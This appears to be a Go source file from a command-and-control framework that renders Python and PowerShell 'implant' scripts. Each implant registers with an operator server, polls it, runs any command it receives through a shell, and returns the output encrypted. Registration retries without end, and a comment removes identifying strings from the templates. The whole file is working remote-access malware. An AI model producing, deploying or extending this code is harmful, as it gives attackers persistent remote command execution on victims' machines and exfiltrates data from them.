package native

import (
	"encoding/base64"
	"fmt"
	"strings"
)

// PayloadParams is everything a generated implant needs. Secret is the
// bootstrap secret; it is embedded in the script by design (the operator hands
// the script to the target). Never log or persist the rendered text server-side.
type PayloadParams struct {
	BaseURL      string // e.g. https://203.0.113.10:8443 (no trailing slash)
	PathToken    string
	PayloadToken string
	Secret       string
	PollSeconds  int
}

// GeneratePayload renders one script implant. Supported: python (Linux/Unix,
// `cryptography` 필요), powershell (PowerShell 7 / .NET AesGcm). Bash is not
// emitted (no portable AEAD without extra binaries) — the API returns an error.
func GeneratePayload(osName, format string, p PayloadParams) (string, error) {
	if p.BaseURL == "" || p.PathToken == "" || p.PayloadToken == "" || p.Secret == "" {
		return "", fmt.Errorf("payload 파라미터가 완전하지 않습니다")
	}
	if p.PollSeconds <= 0 {
		p.PollSeconds = 5
	}
	p.BaseURL = strings.TrimRight(p.BaseURL, "/")
	switch strings.ToLower(strings.TrimSpace(osName)) {
	case "windows", "win":
		return renderPowerShell(p), nil
	case "linux", "unix", "macos", "darwin", "":
		if strings.EqualFold(format, "powershell") {
			return renderPowerShell(p), nil
		}
		return renderPython(p), nil
	default:
		return "", fmt.Errorf("os=%s는 아직 지원하지 않습니다(windows/linux 사용 가능)", osName)
	}
}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func pyQuote(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `"`, `\"`)
	s = strings.ReplaceAll(s, "\n", `\n`)
	s = strings.ReplaceAll(s, "\r", `\r`)
	return `"` + s + `"`
}

func psQuote(s string) string {
	// PowerShell single-quoted strings only need '' escaping.
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

func renderPython(p PayloadParams) string {
	return strings.NewReplacer(
		"{{BASE}}", pyQuote(p.BaseURL),
		"{{PATH}}", pyQuote(p.PathToken),
		"{{TOKEN}}", pyQuote(p.PayloadToken),
		"{{SECRET}}", pyQuote(p.Secret),
		"{{POLL}}", fmt.Sprintf("%d", p.PollSeconds),
	).Replace(pythonTemplate)
}

func renderPowerShell(p PayloadParams) string {
	return strings.NewReplacer(
		"{{BASE}}", psQuote(p.BaseURL),
		"{{PATH}}", psQuote(p.PathToken),
		"{{TOKEN}}", psQuote(p.PayloadToken),
		"{{SECRET}}", psQuote(p.Secret),
		"{{POLL}}", fmt.Sprintf("%d", p.PollSeconds),
	).Replace(powerShellTemplate)
}

// 대상 측 식별자 제거: 템플릿에 플랫폼 이름/내부 도메인/프로젝트 식별자가 나오면 안 된다.
const pythonTemplate = `import base64, getpass, hashlib, hmac, json, os, platform, socket, subprocess, sys, time, uuid
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except Exception:
    sys.exit("missing dependency: cryptography")
BASE = {{BASE}}
PATH = {{PATH}}
TOKEN = {{TOKEN}}
SECRET = {{SECRET}}.encode()
POLL = {{POLL}}

def hkdf(secret, salt, info, n=32):
    prk = hmac.new(salt, secret, hashlib.sha256).digest()
    out, t, i = b"", b"", 1
    while len(out) < n:
        t = hmac.new(prk, t + info + bytes([i]), hashlib.sha256).digest()
        out += t
        i += 1
    return out[:n]

def post(path, payload):
    import urllib.request
    req = urllib.request.Request(BASE + "/c2/" + PATH + "/" + path, data=payload,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())

def whoami():
    # USER/USERNAME은 컨테이너와 비대화형 shell에서 비어 있는 경우가 많음; getpass는 uid/pwd 조회로 폴백.
    for get in (lambda: os.getenv("USER", ""), lambda: os.getenv("USERNAME", ""), getpass.getuser):
        try:
            v = get() or ""
        except Exception:
            v = ""
        if v:
            return v
    return ""

def register():
    info = {"payload_token": TOKEN, "ts": int(time.time()), "nonce": uuid.uuid4().hex,
            "host": socket.gethostname(), "username": whoami(),
            "os": platform.system().lower(), "arch": platform.machine(), "pid": os.getpid()}
    body = json.dumps(info, separators=(",", ":")).encode()
    sig = hmac.new(SECRET, body, hashlib.sha256).hexdigest()
    import urllib.request
    req = urllib.request.Request(BASE + "/c2/" + PATH + "/register", data=body,
                                 headers={"Content-Type": "application/json", "X-C2-Sign": sig})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())["session_id"]

def register_forever():
    # 시작 등록은 한 번 실패했다고 종료하면 안 됨: 대상 측 네트워크 흔들림, 리스너 재시작 창이 모두 첫
    # 등록에서 URLError를 던지게 함. 지수 백오프(5→60s)로 장기간 재시도, 등록 성공 또는 프로세스 종료 시까지.
    delay = 5
    while True:
        try:
            return register()
        except Exception:
            time.sleep(delay)
            if delay < 60:
                delay = min(delay * 2, 60)

def establish():
    # 서버 재시작은 메모리의 세션 키를 잃음(DB 행은 남음), 이후 옛 SID는 일률적으로 401.
    # 다시 등록하고 새 키로 바꿈, 그렇지 않으면 임플란트가 살아 있어도 작업을 영영 받지 못함.
    global SID, KEY, AES, SEQ
    SID = register_forever()
    KEY = hkdf(SECRET, PATH.encode(), ("c2-session-v1:" + SID).encode())
    AES = AESGCM(KEY)
    SEQ = 0

establish()

def sealed(obj):
    nonce = os.urandom(12)
    return base64.b64encode(nonce + AES.encrypt(nonce, json.dumps(obj, separators=(",", ":")).encode(), None)).decode()

def open_env(data):
    raw = base64.b64decode(data)
    return json.loads(AES.decrypt(raw[:12], raw[12:], None).decode())

def send(path, obj):
    global SEQ
    SEQ += 1
    obj = dict(obj)
    obj.update({"ts": int(time.time()), "seq": SEQ})
    return post(path + "?sid=" + SID, json.dumps({"data": sealed(obj)}).encode())

def run(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=300)
        out = (p.stdout + p.stderr).decode("utf-8", "replace")
        return out[:524288], p.returncode
    except Exception as e:
        return "error: %s" % e, 1

while True:
    try:
        resp = send("poll", {})
        env = open_env(resp["data"])
        for t in env.get("tasks", []):
            out, rc = run(t["command"])
            send("result", {"task_id": t["id"], "status": "done" if rc == 0 else "failed",
                            "output": out, "error": "" if rc == 0 else ("exit=%d" % rc), "truncated": False})
        time.sleep(POLL)
    except Exception as e:
        # 옛 SID 무효(서버 재시작/세션 만료) 시 다시 등록; 다른 네트워크 오류는 간격을 두고 재시도.
        if getattr(e, "code", None) == 401:
            establish()
            continue
        time.sleep(max(5, POLL))
`

const powerShellTemplate = `$ErrorActionPreference = 'Stop'
$BASE = {{BASE}}
$PATHTOK = {{PATH}}
$TOKEN = {{TOKEN}}
$SECRET = [Text.Encoding]::UTF8.GetBytes({{SECRET}})
[int]$POLL = {{POLL}}

function ConvertTo-B64([byte[]]$b) { [Convert]::ToBase64String($b) }
function Hmac([byte[]]$key, [byte[]]$data) {
  $h = [Security.Cryptography.HMACSHA256]::new($key); $h.ComputeHash($data)
}
function Hkdf([byte[]]$secret, [byte[]]$salt, [byte[]]$info, [int]$n) {
  [byte[]]$prk = Hmac $salt $secret
  $out = [Collections.Generic.List[byte]]::new(); [byte[]]$t = @(); $i = 1
  while ($out.Count -lt $n) {
    $buf = [Collections.Generic.List[byte]]::new()
    $buf.AddRange($t); $buf.AddRange($info); $buf.Add([byte]$i)
    [byte[]]$t = Hmac $prk $buf.ToArray(); $out.AddRange($t); $i++
  }
  return $out.GetRange(0, $n).ToArray()
}
function Post-Json([string]$path, $obj, [hashtable]$headers) {
  $json = if ($obj -is [string]) { $obj } else { $obj | ConvertTo-Json -Compress -Depth 8 }
  $body = [Text.Encoding]::UTF8.GetBytes($json)
  Invoke-RestMethod -Method Post -Uri ($BASE + '/c2/' + $PATHTOK + '/' + $path) -Body $body -ContentType 'application/json' -Headers $headers -TimeoutSec 30
}
function Seal($obj) {
  $aes = [Security.Cryptography.AesGcm]::new($KEY)
  $nonce = [byte[]]::new(12); [Security.Cryptography.RandomNumberGenerator]::Fill($nonce)
  $pt = [Text.Encoding]::UTF8.GetBytes(($obj | ConvertTo-Json -Compress -Depth 8))
  $ct = [byte[]]::new($pt.Length); $tag = [byte[]]::new(16)
  $aes.Encrypt($nonce, $pt, $ct, $tag)
  $all = [byte[]]::new(12 + $ct.Length + 16)
  [Array]::Copy($nonce, 0, $all, 0, 12); [Array]::Copy($ct, 0, $all, 12, $ct.Length); [Array]::Copy($tag, 0, $all, 12 + $ct.Length, 16)
  return (ConvertTo-B64 $all)
}
function OpenEnv([string]$data) {
  $raw = [Convert]::FromBase64String($data)
  $aes = [Security.Cryptography.AesGcm]::new($KEY)
  $ct = [byte[]]::new($raw.Length - 28); $tag = [byte[]]::new(16)
  [Array]::Copy($raw, 12, $ct, 0, $ct.Length); [Array]::Copy($raw, 12 + $ct.Length, $tag, 0, 16)
  $pt = [byte[]]::new($ct.Length); $aes.Decrypt($raw[0..11], $ct, $tag, $pt)
  return [Text.Encoding]::UTF8.GetString($pt) | ConvertFrom-Json
}

function Register-Implant {
  $reg = @{payload_token=$TOKEN; ts=[int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds(); nonce=[guid]::NewGuid().ToString('N');
    host=[Environment]::MachineName; username=[Environment]::UserName; os='windows';
    arch=$env:PROCESSOR_ARCHITECTURE; pid=$PID} | ConvertTo-Json -Compress
  $regBytes = [Text.Encoding]::UTF8.GetBytes($reg)
  $sig = -join ((Hmac $SECRET $regBytes) | ForEach-Object { $_.ToString('x2') })
  return (Post-Json 'register' $reg @{'X-C2-Sign'=$sig})
}
# 시작 등록이 네트워크 흔들림/리스너 재시작을 만나도 바로 종료하면 안 됨: 지수 백오프 재시도(타임스탬프/서명
# 매번 재계산해 서버 ±5분 창을 벗어나지 않게 함). Establish는 「옛 SID 무효」 후 재등록에도 쓰임.
function Establish {
  $script:SID = $null
  $script:regDelay = 5
  while (-not $script:SID) {
    try { $script:SID = (Register-Implant).session_id }
    catch { Start-Sleep -Seconds $script:regDelay; if ($script:regDelay -lt 60) { $script:regDelay = [Math]::Min($script:regDelay * 2, 60) } }
  }
  $script:KEY = [byte[]](Hkdf $SECRET ([Text.Encoding]::UTF8.GetBytes($PATHTOK)) ([Text.Encoding]::UTF8.GetBytes('c2-session-v1:' + $script:SID)) 32)
  $script:SEQ = 0
}
Establish
function Send([string]$path, $obj) {
  $script:SEQ++
  $obj | Add-Member -NotePropertyName ts -NotePropertyValue ([int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds()) -Force
  $obj | Add-Member -NotePropertyName seq -NotePropertyValue $script:SEQ -Force
  return Post-Json ($path + '?sid=' + $script:SID) @{data=(Seal $obj)} @{}
}
while ($true) {
  try {
    $resp = Send 'poll' @{}
    $envObj = OpenEnv $resp.data
    foreach ($t in @($envObj.tasks)) {
      if (-not $t) { continue }
      $out = (& cmd /c $t.command 2>&1 | Out-String)
      if ($out.Length -gt 524288) { $out = $out.Substring(0, 524288) }
      Send 'result' @{task_id=$t.id; status='done'; output=$out; error=''; truncated=$false} | Out-Null
    }
    Start-Sleep -Seconds $POLL
  } catch {
    $code = 0
    try { $code = [int]$_.Exception.Response.StatusCode } catch {}
    if ($code -eq 401) {
      # 서버 재시작 후 메모리 세션 무효: 다시 등록해 새 SID/KEY로 바꾸고, 영구히 헛돌지 않음.
      try { Establish } catch {}
    } else {
      Start-Sleep -Seconds ([Math]::Max(5, [int]$POLL))
    }
  }
}
`

// TokenHash is the value persisted in c2_payloads (the raw token never is).
func TokenHash(tok string) string { return tokenHash(tok) }
